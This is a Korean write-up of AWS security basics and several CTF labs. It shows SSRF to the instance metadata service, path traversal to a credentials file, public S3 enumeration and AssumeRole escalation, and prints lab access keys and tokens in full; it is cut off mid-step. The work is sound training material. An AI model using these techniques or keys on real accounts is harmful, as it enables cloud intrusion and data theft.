---
title: "AWS Cloud 보안"
date: "2026-10-30T19:54:00"
status: "정리 완료"
tags: ["AWS", "클라우드", "Cloud", "Security", "침투", "Write-up"]
---

## AWS란

- **AWS(Amazon Web Services)** : 아마존이 운영하는 클라우드 서비스

* 직접 서버를 구축할 필요 없이 **인터넷으로 다양한 자원을 사용**할 수 있고, 다양한 **지역(Region)에 서버가 존재**하여 원하는 위치의 서버를 대여가능
* 컴퓨팅 서버, DB, 인공지능 뿐만 아니라 서버 로그 분석, UX 개선, 사물 인터넷 등 다양한 리소스를 빌릴 수 있고, 리소스 간의 연결을 통해 **다양한 상호작용을 구현**할 수 있음
  - 리소스 간의 상호작용의 예시 : 컴퓨팅 서버에서 웹사이트를 서빙하고 DB 리소스과 연결, 인공지능 서버에 LLM을 구동해서 웹사이트의 챗봇을 제작
* 이런 식으로 다양한 제품들이 서로 연결되어 있기에 한 제품에 취약점이 발견되어 탈취가 가능한 경우, 다른 제품에도 접근할 수 있는 이른바 **AWS 침투**가 가능

## AWS 사용법

### AWS에 접근하는 법

- AWS의 리소스에 접근할 수 있는 방법은 크게 4가지로 구분

1. **AWS Management Console** : 웹에서 접근할 수 있는 관리 페이지, 가장 일반적인 AWS 접근 방법
2. **AWS CLI** : CMD와 같은 콘솔창에서 명령어로 사용 가능한 CLI
3. **SDK** : Java, Python, .NET 등의 언어에서 프로그램 제작 시 사용 가능한 Kits
4. **API** : REST API로 서버에 요청하여 접근

- 만약 AWS에서 신원을 확인할 수 있는 AWS 계정이나 AWS 엑세스 키, 시크릿 키가 있다면 위 방법들을 통해 접근 권한이 있는 리소스에 접근 가능

#### AWS CLI 사용법

- CTF나 Wargame 등에서 AWS에 접근해야 하는 경우, 대부분 CLI를 사용\
  Real World에서 AWS 침투를 시도할 때에도 아이디 비밀번호 같은 계정 정보보단 엑세스 키를 탈취하는 경우가 있기에 CLI를 주요 사용
- AWS CLI의 명령 구조와 기본적인 명령어를 알아둔다면, 위와 같은 상황에서 유용할 수 있음
- 아래 사진의 URL에 접속하여 AWS CLI를 설치

![https://docs.aws.amazon.com/ko_kr/cli/latest/userguide/getting-started-install.html](./images/image_mw4t7bn7_o6yu.png)

- AWS CLI는 아래와 같은 명령 구조를 가짐
  - command : AWS CLI로 접근할 리소스 명을 의미
  - subcommand : 리소스에서 수행할 작업명을 의미
  - options and parameters : 수행할 작업의 파라미티 혹은 CLI를 사용할 때의 옵션을 의미

```bash
aws <command> <subcommand> [options and parameters]
```

- 하지만 wait 명령은 예외로 아래와 같은 명령 구조를 사용해야함\
  이를 사용하면 명령이 완료될 때까지 기다린 후 다음 단계로 넘어가며 실패할 경우 후속 단계로 이동하지 않게 하기 위해 사용됨

```bash
aws <command> wait <subcommand> [options and parameters]
```

- 또한 CLI가 익숙하지 않다면 명령을 몰라 사용하기 힘들기 때문에, 아래 명령으로 설정을 하면 자동완성 기능을 사용할 수 있음

```bash
aws configure set cli_auto_prompt on
```

![자동완성 기능을 활성화 한 후 AWS CLI를 구동한 모습](./images/image_mw4v5k89_sp5q.png)

- 위 설정과 기초 사용법을 숙지하면 앞으로 공부하는데 큰 문제 없을 것으로 생각함

### AWS 서비스와 리소스

- AWS는 EC2, S3, IAM 등 다양한 서비스와 리소스를 제공하며, 각 리소스는 ARN 같은 고유한 식별 정보를 가짐
- **ARN(Amazon Resource Name)** : AWS 리소스를 식별하기 위한 이름\
  IAM 정책에서 접근 대상 리소스를 지정할 때도 사용됨
  - 기본 구조: `arn:partition:service:region:account-id:resource`
  - 예시: `arn:aws:s3:::ctf-backups/backups/db.sql`
  - 리소스 종류에 따라 ARN의 구조가 일부 달라질 수 있으며, 리전이나 계정 ID가 생략되기도 함

#### IAM

- AWS에서 신원(Identity)과 접근(Access)에 대한 권한을 관리(Management)할 수 있는 서비스
- 4가지의 리소스로 사용자 및 앱이 다른 리소스에 접근할 수 있는지, 어떠한 동작을 수행할 수 있는지를 설정함

1. **IAM Users** : AWS 리소스에 접근하는 사용자나 앱을 의미\
   각 User에 정책을 적용시켜 특정 접근은 허용하고, 특정 접근은 거부하는 식으로 권한 관리가 가능
   1. 사람의 역할에 맞게 특정 리소스만 (관리자는 모든 리소스, 서버 개발자는 EC2 리소스)
   2. 어플리케이션이 서비스에 엑세스 (EC2에 IAM Role을 부여해 SDK로 DB 리소스에만 접근)
2. **IAM Groups** : AWS 리소스에 접근하는 User의 묶음을 의미\
   하나의 그룹에 여러명의 사용자를 지정해서 공통적으로 권한을 주어야 하는 상황일때 유용
   1. 개발자 그룹은 EC2 인스턴스 수정을 부여, 경영지원팀 그룹은 리포트를 받아볼 수 있는 권한만 부여

3. **IAM Policy** : 사용자와 그룹, 역할이 무엇을 할 수 있는지에 대한 정책을 의미\
   아래와 같이 여러가지 타입으로 분류될 수 있음
   | 타입 명 | 설명 | 적용 대상 | 특징 | 예시 |
   |---|---|---|---|---|
   | Identity-based Policy | IAM 신원이 수행할 수 있는 작업을 허용/거부 | IAM User, Group, Role | 신원에 연결되는 권한 정책 | User1에게 S3 읽기 허용 |
   | Resource-based Policy | 리소스에 접근할 수 있는 주체와 작업을 정의 | 일부 AWS 리소스 | AWS 리소스 자체에 적용 | S3 버킷에 특정 User의 접근 허용 |
   | Managed Policy | 독립적으로 생성,관리되는 정책 | IAM User, Group, Role | 재사용 가능 | User1과 User2에 동일한 S3 읽기 정책 연결 |
   | Inline Policy | 특정 신원에 직접 포함되는 정책 | IAM User, Group, Role | 신원에 종속되며 재사용 불가 | User1 전용 S3 읽기 정책 |
   | Trust Policy | 누가 IAM Role을 맡을 수 있는지 정의 | IAM Role | Resource-based Policy의 특수한 형태 | EC2 서비스가 WebServerRole을 맡도록 허용 |
   1. IAM Policy는 JSON 형식으로 작성되며, CLI를 통해 Policy를 읽어올 때에도 JSON 형식으로 출력됨

4. **IAM Role** : IAM User, AWS 서비스 또는 외부 신원이 일시적으로 맡을 수 있는 IAM Identity, 일반적으로 임시 자격 증명을 통해 Role의 권한을 사용

- 이와 같이 IAM에서 사용자나 앱의 리소스 접근을 관리하고, 이를 기반으로 리소스간의 상호작용이나 사용자의 리소스 관리를 원활하게 진행
- 다만 IAM에서 정책을 설정할 때 오류가 존재한다면 다른 리소스 접근, 권한 상승 등의 심각한 취약점으로 연결될 수 있음

#### EC2

- 사용자의 필요에 따라 탄력적으로(Elastic) 컴퓨팅(Compute) 자원을 대여하는 클라우드(Cloud) 서비스
- 가상환경 이미지(AMI)를 기반으로 인스턴스라고 불리는 컴퓨팅 자원을 대여할 수 있음
  - AMI은 OS 뿐만 아니라 CPU 아키텍처, 사전 설치 소프트웨어 등 쉽게 인스턴스를 생성할 수 있게 작성된 템플릿의 역할을 수행
  - 또한 AMI는 기존에 작업해둔 인스턴스를 기반으로 사용자가 직접 생성할 수도 있으며, 이를 활용하면 인스턴스를 그대로 복제할 수 있음
- 인스턴스는 그 유형 그룹에 따라 특화된 작업이 아래와 같이 나눠짐
  | **인스턴스 유형 그룹** | **사용 예시** |
  |---|---|
  | **범용(t1\~4, m3\~9 등)** | 트래픽이 적은 웹 서버 |
  | **컴퓨팅 최적화(c1\~8 등)** | 비디오 인코딩 |
  | **메모리 최적화(r4\~9, x1 등)** | 분산 메모리 캐싱 |
  | **스토리지 최적화(h1, d2, i2\~4 등)** | 로그 또는 데이터 처리 앱 |
  | **가속 컴퓨팅(g2\~7, p3\~6 등)** | 머신 러닝 |
- 인스턴스는 이미지를 포함하고 있는 저장공간인 EBS를 스토리지로 구동됨
  - 크기, 볼륨 유형, 암호화 여부 등을 설정할 수 있음
- 인스턴스는 VPC 내부의 Subnet에 배치되며, Private IP를 할당받아 같은 VPC의 다른 리소스와 통신할 수도 있음
  - **VPC (Virtual Private Cloud)** : AWS에서 제공하는 논리적으로 격리된 가상 네트워크
  - **Subnet** : VPC의 IP 주소 범위를 나눈 네트워크 영역
  - **Route Table** : 네트워크 트래픽이 이동할 경로를 정의
  - **Security Group** : EC2 등의 네트워크 인터페이스에 적용되는 가상 방화벽으로, 인바운드 및 아웃바운드 트래픽을 제어
- 인스턴스는 IAM Instance Profile을 통해 IAM에서 생성한 Role을 연결받을 수 있고, 연결된 Role의 임시 자격 증명을 받아 SDK나 API로 다른 리소스에 접근할 수 있음
  - **IMDS(Instance Metadata Service)** : 인스턴스에서 MetaData를 취득할 수 있도록 지원하는 서비스, 이를 통해 임시 자격 증명을 조회할 수 있음
  - IMDS는 2가지 버전이 있으며, v2는 항상 지원됨 (v1 추가 지원이 선택)
    - **IMDSv1:** 별도 토큰 없이 단순한 request/response 방식으로 자격 증명 조회가 가능
    - **IMDSv2:** 세션 토큰 발급 절차를 요구하여 토큰 취득 후 MetaData 취득 시 토큰을 활용
  - 단, IMDS는 인스턴스 내부에서 http 요청으로 접근할 수 있으므로 인스턴스 내부 소프트웨어에 SSRF나 RCE 같은 취약점이 발견되면, 인스턴스의 임시 자격 증명을 탈취할 수 있음

#### S3

- 간단한(Simple) 객체 스토리지(Storage) 서비스(Service)
- 일반적인 파일 시스템과 달리 평면적인 객체 저장소이지만, 아래의 요소들을 제공하여 디렉터리 구조처럼 객체를 계층적으로 표현할 수 있음
  | 주요 구성 요소 | 설명 |
  | :----- | :----------------------------------------------- |
  | Bucket | 객체를 저장하는 논리적 저장 공간 |
  | Object | S3에 저장되는 데이터와 메타데이터 |
  | Key | 버킷 내부에서 객체를 식별하는 이름 |
  | Prefix | Key의 앞부분으로, 객체를 논리적으로 묶는 데 사용 |
- 예시로 아래와 같은 Key의 객체가 있다고 가정한다면,

```
backups/mysql-2026-10-01.sql.gz
```

- 여기서 `backups`은 디렉토리가 아닌 Prefix고, 이런 객체가 저장되는 공간이 Bucket이 됨
- 또한 S3는 버전 시스템이 존재하며, Object에 버전 ID를 붙이고 버전 관리 및 백업 기능을 제공
  - 일반적인 `DeleteObject`는 Delete Marker를 생성해 현재 객체가 삭제된 것처럼 보이게 함.
  - 기존 버전은 보존되며 `s3:GetObjectVersion` 권한으로 접근할 수 있음.
  - 특정 버전을 영구 삭제했다면 해당 버전은 더 이상 조회할 수 없음.
- S3 버킷은 기본적으로는 Private로 설정되어 있으나, 외부에서 접근할 경우를 위해 아래처럼 따로 권한 설정이 가능
  | 구분 | IAM Policy | S3 ACL | **pre-signed URL** |
  |---|---|---|---|
  | 특징 | IAM 주체, 리소스에 권한 설정 | 접근 주체별 권한 목록 | URL에 서명 정보가 존재 |
  | 계정별 접근 제어 | 가능 | 가능 | 불가능 |
  | 버킷별 접근 제어 | 가능 | 가능 | 버킷 대상 요청에 서명하여 설정 |
  | 객체별 접근 제어 | 가능 | 가능 | 객체 대상 요청에 서명하여 설정 |
  | 요청별 접근 제어 | 가능 | 정해진 권한만 지원 | 가능 |
  | IP 주소/도메인 단위 제어 | 가능 (조작될 수 있음) | 불가능 | 불가능 |
  | 유효 기간 지정 | 시간 조건 설정 가능 | 불가능 | 가능 |

#### STS(Security Token Service)

임시 자격 증명 발급 (작성 중)

## AWS 환경에 침투하기 (CTF)

### **Intro to AWS IAM Enumeration**

- CTF LAB을 시작하면 아래에서 Access key ID와 Secret access key를 확인할 수 있음

![](./images/image_mw20wiei_96sl.png)

- `aws configure` 명령어를 입력하여 엑세스 키를 설정할 수 있음

```

AWS Access Key ID [****************MHOA]: AKIA3SFMDAPOU4QKZLGO
AWS Secret Access Key [****************eDK7]: OIMngHtqvAZkRf6D8s7HJ2KQKnUoBTqNBX9Nk+11
Default region name [None]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n
```

- `aws sts get-caller-identity` 명령을 통해 인증된 AWS Identity를 확인할 수 있음

```json
{
  "UserId": "AIDA3SFMDAPOWFB7BSGME",
  "Account": "794929857501",
  "Arn": "arn:aws:iam::794929857501:user/dev01"
}
```

- LAB에서 할당해준 dev01 계정으로 제대로 인증된 것을 확인
- `aws iam list-attached-user-policies --user-name <이름>`으로 연결된 Managed Policy를 확인할 수 있음

```json
{
  "AttachedPolicies": [
    {
      "PolicyName": "AmazonGuardDutyReadOnlyAccess",
      "PolicyArn": "arn:aws:iam::aws:policy/AmazonGuardDutyReadOnlyAccess"
    },
    {
      "PolicyName": "dev01",
      "PolicyArn": "arn:aws:iam::794929857501:policy/dev01"
    }
  ]
}
```

- Inline Policy는 `aws iam list-user-policies --user-name <이름>`으로 확인할 수 있음

```json
{
  "PolicyNames": ["S3_Access"]
}
```

- `aws iam get-user-policy --user-name <이름> --policy-name <정책명>`으로 세부 정책 사항을 조회할 수 있음

```json
{
  "UserName": "dev01",
  "PolicyName": "S3_Access",
  "PolicyDocument": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Effect": "Allow",
        "Action": ["s3:ListBucket", "s3:GetObject"],
        "Resource": [
          "arn:aws:s3:::hl-dev-artifacts",
          "arn:aws:s3:::hl-dev-artifacts/*"
        ]
      }
    ]
  }
}
```

- `hl-dev-artifacts` S3에서 `ListBucket`과 `GetObject`를 허용하는 것을 확인
- `aws s3 ls s3://hl-dev-artifacts/`를 통해 S3의 파일들을 확인

```
2023-10-02 05:39:53       1235 android-kotlin-extensions-tooling-232.9921.47.pom
2023-10-02 05:39:53     214036 android-project-system-gradle-models-232.9921.47-sources.jar
2023-10-02 05:38:05         32 flag.txt
```

- flag.txt가 있는 것을 확인하고 `aws s3 cp` 명령어를 사용하여 flag.txt를 터미널로 복사하여 출력하게 하면 파일 내용을 확인 가능

```bash
aws s3 cp s3://hl-dev-artifacts/flag.txt -
실제 플래그 문자열이 출력됨
```

- Flag 제출 확인

![flag를 제출하여 체크표시가 생긴 모습](./images/image_mw23nmpe_8ks2.png)

### **SSRF to Pwned**

- CTF LAB을 시작하면 웹사이트 링크를 제공

![](./images/image_mwetskam_0doj.png)

- 들어가서 `Status`를 누르면 서비스 상태를 확인할 수 있는 페이지가 뜸

![](./images/image_mwetv72c_veuf.png)

- URL를 확인하면 SSRF가 의심되는 쿼리가 존재

![](./images/image_mwetwaty_11h1.png)

- Burp Suite를 사용해 요청을 잡고 값을 변조\
  IMDS의 ip로 값을 변조하여 SSRF를 확인

![SSRF에 성공](./images/image_mweu2nj8_mq4g.png)

- `/latest/meta-data/iam/security-credentials/`에 접근하여 IAM Role 확인

![](./images/image_mweu4a63_ba7z.png)

![](./images/image_mweu4pdl_6jap.png)

- 확인한 IAM Role으로 접근하여 임시 자격 증명을 조회

![](./images/image_mweu63jo_jy9d.png)

- AWS CLI로 이동하여 해당 자격 증명 입력

```
> aws configure
AWS Access Key ID [****************XEHU]: ASIARQVIRZ4UKKS3D5OR
AWS Secret Access Key [****************/gb9]: enxK7w/kFnYnB9lA4IE3jYDMphKXBFTLHnuZCqAW
AWS Session Token [None]: IQoJb3JpZ2luX2VjELv//////////wEaCXVzLWVhc3QtMSJGMEQCIFB6qGfnX/I3iwZpDw6uSgVLd97uYw3mIbl1R9mEwKSfAiAqfcIYGko1FyH3tQagAXa7juvCKavQJYHw0yU3LsDEjyrEBQiE//////////8BEAAaDDEwNDUwNjQ0NTYwOCIMUb5MX8a97FoqO35TKpgFwiJNlk9P8qjhuor7FwcRqxaKiIai88v1Bj7VNRKqTRXr3ixkRLyGRxcqs4Uesc4jWO+tuKl+nlFYSASppaUsomPgbYqSrN5wik+TmY9jB/8xnr0kufQAPqU3plhZk3SD4MaF+KFyATD6P984YcJhTvAT8U4k3RLl7lMsBLVUxuRefNYX2in5IsDgS9tobQy81AdGSA+rmpOPCl5vMMXAFejGg5JZJvOsrsOBHWlOdSl86d111qIwMkXfWWXjXrtpDuGDxCRZM7y8c2U1n2pGtEP5ri8WhkyEgays8TE3ayO2IblPlLaj8tR/x7U6LKebZlyFiXr2UV8gpWYW46qCLe1RDx8S45cUmoDYaewbj2zl7UfEA4Pe+/XOxd5tUUNWtduqAvGZvCo8FSGGN7AN9bW+oxI1wBnSmq56r0nO7JEbdb3MSonkXifxrFYawWsLFtXIM1/fp0epExx9TtJohbxi4SAnyG6jXdbmpKinDrdpBKcHDdsPiyDzIdlyrNpNGUiLiNyO1w7l4MBuLQn2HdSzRwRYeojO4UWXiALmno2FL5BK37cVQa6aQQRXPs7y+tSKyqeKRJ4mF79F/QzXuS7RtGXw2sMHv18GW7FnNDRbqCyHt+sB29IwETb2GvpBLEN23FJoBWg+oD6qbApdwHpV0WbXoQxMl7AHD2wfxXJq/D236y3UQFPro7vHoMJEEreldhieAiKwl+V/ALcBd5pLh/n3P2p3DWkkerHvmF5zNddtg71lTSF3vRq71R94APDpttmeHVwtL59oLqKy6LjK62i5ZSlAOzMQCzf3xEel0tMziTRcHfVIszD3+AANJPurf84P/onAGLcHF+Qo1CGUPGMPRlEcAr4u2ahqxWyGldKvnqvPXDDIy9vXBjqyAabSwsEIPA7lVOVPfTRwssvx22V9Gh9nCSjNuQy4I9Ouf4poViz0wNJ1TlXXodNrG5r06uQwxUVq4oVfwwi1i0pIsc+C03BYJKKv6qq9DkIUE6eT/uyojSq9AtZo2odqqnKwSv/N9DzzkUQPnvPEGRYyl+0mwuBJpe/Heo8avjJRGqCCXAJ9SHtXSULR5rlxgXNf3OB+Yj4kyyU8Se+t/9AFGnetR9gZPrWcAqA2aUPuL5I=
Default region name [us-east-1]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n


```

- `aws sts get-caller-identity`으로 확인

```json
{
  "UserId": "AROARQVIRZ4UCHIUOGHDS:i-0199bf97fb9d996f1",
  "Account": "104506445608",
  "Arn": "arn:aws:sts::104506445608:assumed-role/MetapwnedS3Access/i-0199bf97fb9d996f1"
}
```

- 탈취한 자격증명으로 무엇을 할 수 있는지 확인

```
> aws iam list-attached-role-policies --role-name MetapwnedS3Access

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListAttachedRolePolicies operation: User: arn:aws:sts::104506445608:assumed-role/MetapwnedS3Access/i-0199bf97fb9d996f1 is not authorized to perform: iam:ListAttachedRolePolicies on resource: role MetapwnedS3Access because no identity-based policy allows the iam:ListAttachedRolePolicies action. Go to https://us-east-1.console.aws.amazon.com/iam/home?region=us-east-1#/authorization-details/b4hbg8vbrcbjnxo3vbf4t3qw5 for complete details, or call the GetRequestAuthorizationDetails API with the following authorization id: b4hbg8vbrcbjnxo3vbf4t3qw5


> aws iam list-role-policies --role-name MetapwnedS3Access

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListRolePolicies operation: User: arn:aws:sts::104506445608:assumed-role/MetapwnedS3Access/i-0199bf97fb9d996f1 is not authorized to perform: iam:ListRolePolicies on resource: role MetapwnedS3Access because no identity-based policy allows the iam:ListRolePolicies action. Go to https://us-east-1.console.aws.amazon.com/iam/home?region=us-east-1#/authorization-details/8ftcnliwtf7b6td4wp5eoqd4c for complete details, or call the GetRequestAuthorizationDetails API with the following authorization id: 8ftcnliwtf7b6td4wp5eoqd4c

```

- 당장 IAM Policy는 조회가 불가능
- 웹 사이트에서 s3 bucket이 사용되는 것을 확인

![](./images/image_mweuipi5_p5pu.png)

- 해당 버킷을 조회해 보니 `flag.txt` 확인

```
> aws s3 ls s3://huge-logistics-storage
                           PRE backup/
                           PRE web/

> aws s3 ls s3://huge-logistics-storage/backup/
2023-06-01 07:14:05          0
2023-06-01 07:14:47       3717 cc-export2.txt
2023-06-01 23:38:27         32 flag.txt
```

- Flag를 확인하고 제출

```
> aws s3 cp s3://huge-logistics-storage/backup/flag.txt -
실제 플래그 문자열이 출력됨
```

![flag를 제출하여 체크표시가 생긴 모습](./images/image_mweuliqk_g601.png)

### **Path Traversal to AWS credentials to S3**

- CTF LAB을 시작하면 IP를 제공

![](./images/image_mwev1xtb_w6v6.png)

- http로 접속하면 사이트가 나옴

![](./images/image_mwev2woo_3cze.png)

- 회원가입 후 `invoices` 주소로 이동하면 CSV를 다운로드 받을 수 있는 곳이 있음

![](./images/image_mwev52fu_kl20.png)

- Burp Suite를 통해 CSV 요청 패킷을 분석

![](./images/image_mwev7tpl_2mos.png)

![](./images/image_mwev8dcr_bw7q.png)

- Path Traversal로 의심되는 패킷을 확인
- `etc/passwd`로 Path Traversal 검증

![etc/passwd가 조회되는 것을 확인](./images/image_mwevov2m_vsmw.png)

- `etc/passwd`에서 홈 디렉토리 위치 확인
- `.aws/credentials`에서 크레덴셜 조회
- AWS CLI로 크레덴셜 옮기기
- 탈취한 크레덴셜로 할 수 있는 것 조회

### **AWS S3 Enumeration Basics**

- CTF LAB을 시작하면 웹사이트 링크를 제공

![](./images/image_mwbxydld_4zqt.png)

- 들어가서 POST 요청을 날리면 405 에러가 뜸

![](./images/image_mwby7tjk_hit0.png)

- CSS, JS 등을 가져오는 주소가 S3인 것을 확인\
  (해당 객체의 접근은 Public으로 설정한 것으로 보임)

![](./images/image_mwby9jsm_2xdl.png)

- 이를 통해 S3 Bucket 이름이 `dev.huge-logistics.com`이라는 것을 알 수 있음
- `--no-sign-request` 옵션을 통해 CLI로 sign 없이 요청을 보냄

```
> aws s3 ls s3://dev.huge-logistics.com/ --no-sign-request
                           PRE admin/
                           PRE migration-files/
                           PRE shared/
                           PRE static/
2023-10-17 02:00:47       5347 index.html
```

- Prefix들과 html 파일 Object의 존재를 알 수 있음
- 조회가 가능한 Prefix들을 확인

```
> aws s3 ls s3://dev.huge-logistics.com/static/ --no-sign-request
2023-10-17 00:08:26          0
2023-10-17 01:52:30      54451 logo.png
2023-10-17 01:52:30        183 script.js
2023-10-17 01:52:31       9259 style.css

> aws s3 ls s3://dev.huge-logistics.com/admin/ --no-sign-request

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListObjectsV2 operation: Access Denied


> aws s3 ls s3://dev.huge-logistics.com/shared/ --no-sign-request
2023-10-17 00:08:33          0
2026-06-20 07:23:43       1877 hl_migration_project.zip

> aws s3 ls s3://dev.huge-logistics.com/migration-files/ --no-sign-request

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListObjectsV2 operation: Access Denied
```

- `static/`과 `shared/`가 조회 가능하고, `shared/`에 `hl_migration_project.zip`의 존재를 확인
- `hl_migration_project.zip`를 다운로드

```
> aws s3 cp s3://dev.huge-logistics.com/shared/hl_migration_project.zip . --no-sign-request
download: s3://dev.huge-logistics.com/shared/hl_migration_project.zip to .\hl_migration_project.zip
```

- 압축파일을 확인해보니 파워쉘 스크립트를 발견

![](./images/image_mwbzihwu_ejn2.png)

- 스크립트에 변수로 선언된 엑세스 키를 발견

![](./images/image_mwbzldwf_aiz4.png)

- 획득한 엑세스 키로 s3 접근

```
> aws configure
AWS Access Key ID [****************IEG6]: AKIA3SFMDAPOWMWJSZZZ
AWS Secret Access Key [****************JigD]: LUW9EchlWZVl2Sfio7SriU3iX4dvxzAGKsLscZLw
Default region name [None]: us-east-1
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n

> aws s3 ls s3://dev.huge-logistics.com/admin/
2023-10-17 00:08:38          0
2024-12-02 23:57:44         32 flag.txt
2023-10-17 05:24:07       2425 website_transactions_export.csv
```

- admin Prefix에서 `flag.txt` 발견 후 조회 시도

```
> aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt -
download failed: s3://dev.huge-logistics.com/admin/flag.txt to - An error occurred (403) when calling the HeadObject operation: Forbidden

> aws s3 cp s3://dev.huge-logistics.com/admin/website_transactions_export.csv -
download failed: s3://dev.huge-logistics.com/admin/website_transactions_export.csv to - An error occurred (403) when calling the HeadObject operation: Forbidden
```

- `flag.txt`와 같은 Prefix인 `website_transactions_export.csv`도 조회 실패
- migration-files Prefix를 조회

```
> aws s3 ls s3://dev.huge-logistics.com/migration-files/
2023-10-17 00:08:47          0
2023-10-17 00:09:26    1833646 AWS Secrets Manager Migration - Discovery & Design.pdf
2023-10-17 00:09:25    1407180 AWS Secrets Manager Migration - Implementation.pdf
2023-10-17 00:09:27       1853 migrate_secrets.ps1
2026-01-31 04:53:58       2494 test-export.xml
```

- 파일 전부 다운로드

```
> aws s3 cp "s3://dev.huge-logistics.com/migration-files/AWS Secrets Manager Migration - Discovery & Design.pdf" .
download: s3://dev.huge-logistics.com/migration-files/AWS Secrets Manager Migration - Discovery & Design.pdf to .\AWS Secrets Manager Migration - Discovery & Design.pdf

> aws s3 cp "s3://dev.huge-logistics.com/migration-files/AWS Secrets Manager Migration - Implementation.pdf" .
download: s3://dev.huge-logistics.com/migration-files/AWS Secrets Manager Migration - Implementation.pdf to .\AWS Secrets Manager Migration - Implementation.pdf

> aws s3 cp s3://dev.huge-logistics.com/migration-files/migrate_secrets.ps1 .
download: s3://dev.huge-logistics.com/migration-files/migrate_secrets.ps1 to .\migrate_secrets.ps1

> aws s3 cp s3://dev.huge-logistics.com/migration-files/test-export.xml .
download: s3://dev.huge-logistics.com/migration-files/test-export.xml to .\test-export.xml
```

- 다운로드한 파일들에서 두가지의 엑세스 키를 획득

![test-export.xml](./images/image_mwc0g7mr_k3ld.png)

![migrate_secrets.ps1](./images/image_mwc0h65s_0fbe.png)

- `test-export.xml`에서 얻은 엑세스 키로 `flag.txt` 조회

```
> aws configure
AWS Access Key ID [****************SZZZ]: AKIA3SFMDAPO6DGDLJAG
AWS Secret Access Key [****************cZLw]: 2ubzcvelAwcckpExEsSd5fUfPeF241d40LFUqUsu
Default region name [us-east-1]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n

> aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt -
실제 플래그 문자열이 출력됨
```

- flag는 획득했으나 `migrate_secrets.ps1`에서 얻은 엑세스 키로도 `flag.txt` 조회 시도

```
> aws configure
AWS Access Key ID [****************LJAG]: AKIA3SFMDAPOWOWKXEHU
AWS Secret Access Key [****************qUsu]: MwGe3leVQS6SDWYqlpe9cQG5KmU0UFiG83RX/gb9
Default region name [us-east-1]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n

> aws s3 cp s3://dev.huge-logistics.com/admin/flag.txt -
download failed: s3://dev.huge-logistics.com/admin/flag.txt to - An error occurred (403) when calling the HeadObject operation: Forbidden
```

- 아무튼 flag 제출

![flag를 제출하여 체크표시가 생긴 모습](./images/image_mwc0phnq_wczk.png)

### **Breach in the Cloud**

- CTF LAB에서 제공된 엑세스 키를 `aws configure`를 통해 설정

```
> aws configure
AWS Access Key ID [****************ZLGO]: AKIARSCCN4A3WD4RO4P4
AWS Secret Access Key [****************k+11]: Wv7hFnshIshgrDKFvlrclgImQNr0az/XgzjxK7QJ
Default region name [None]:
Default output format [None]:

Configure AWS skills and the AWS MCP server for your AI coding agent(s)? [y/n/never]: n
```

- `aws sts get-caller-identity` 명령을 통해 현재 인증된 신원을 확인

```json
{
  "UserId": "AIDARSCCN4A3X2YWZ37ZI",
  "Account": "107513503799",
  "Arn": "arn:aws:iam::107513503799:user/temp-user"
}
```

- `temp-user` 계정으로 인증된 것을 확인 후 연결된 Managed Policy 조회를 시도했으나, 권한 부족(`AccessDenied`)으로 실패

```
> aws iam list-attached-user-policies --user-name temp-user

aws: [ERROR]: An error occurred (AccessDenied) when calling the ListAttachedUserPolicies operation: User: arn:aws:iam::107513503799:user/temp-user is not authorized to perform: iam:ListAttachedUserPolicies on resource: user temp-user because no identity-based policy allows the iam:ListAttachedUserPolicies action.
```

- `aws iam list-user-policies` 명령어로 Inline Policy를 조회하여 `test-temp-user` 정책이 존재하는 것을 확인

```json
{
  "PolicyNames": ["test-temp-user"]
}
```

- `aws iam get-user-policy`로 해당 정책의 세부 사항을 조회

```json
{
  "UserName": "temp-user",
  "PolicyName": "test-temp-user",
  "PolicyDocument": {
    "Version": "2012-10-17",
    "Statement": [
      {
        "Sid": "VisualEditor0",
        "Effect": "Allow",
        "Action": "sts:AssumeRole",
        "Resource": "arn:aws:iam::107513503799:role/AdminRole"
      }
    ]
  }
}
```

- 정책을 확인해보면 `temp-user`가 `arn:aws:iam::107513503799:role/AdminRole` 역할로 권한을 전환(`sts:AssumeRole`)할 수 있음을 확인
- `aws sts assume-role` 명령어로 `AdminRole` 역할 Assume 수행
  - 역할 전환 시 대상 역할의 전체 ARN(`--role-arn`)과 세션 이름(`--role-session-name`)을 지정해야 함

```
> aws sts assume-role --role-arn arn:aws:iam::107513503799:role/AdminRole --role-session-name test
{
    "Credentials": {
        "AccessKeyId": "ASIARSCCN4A33XIFIEG6",
        "SecretAccessKey": "Zcqgv3USSOpZcNnyfVzuIL/Bsxxsr2wgOq8gJigD",
        "SessionToken": "FwoGZXIvYXdzEGwaDPkUOMxI/053CK8cliKoAYdOZqbFWcEmXEPFih03LBUd2YztgFRmJqcy0yFD8wflldWLMFjw6mXyUVgsY45d2beoN7tDBitkZvbfDX6J7s6XH1fTabDWdlCHKsXellqRx/PZpSXNCw5a5bp8y8KS/0aiHn3wLcX2Jb1WNQWEXk0LHJAU7nxV9q6SSffFNzHyEwcC2yfE9V703zz4DzmPoW+3U+ZsziE2RovtprPD5O4+gFxGNvB5Cyiru8bXBjItH4y89UfgY0bj09x0WpAPcIGg6F7QTEmB+37GKoN0DiEnbpx4lT8hcMaGLeme",
        "Expiration": "2026-11-09T11:17:15+00:00"
    },
    "AssumedRoleUser": {
        "AssumedRoleId": "AROARSCCN4A34V23XHK6I:test",
        "Arn": "arn:aws:sts::107513503799:assumed-role/AdminRole/test"
    },
    "PackedPolicySize": 8,
    "SessionTokenUtilization": 8,
    "SessionTokenSize": 332
}
```

- 반환된 임시 자격 증명(AccessKeyId, SecretAccessKey, SessionToken)을 `aws configure`에 입력하여 자격 증명 갱신

```
> aws configure
AWS Access Key ID [****************O4P4]: ASIARSCCN4A33XIFIEG6
AWS Secret Access Key [****************K7QJ]: Zcqgv3USSOpZcNnyfVzuIL/Bsxxsr2wgOq8gJigD
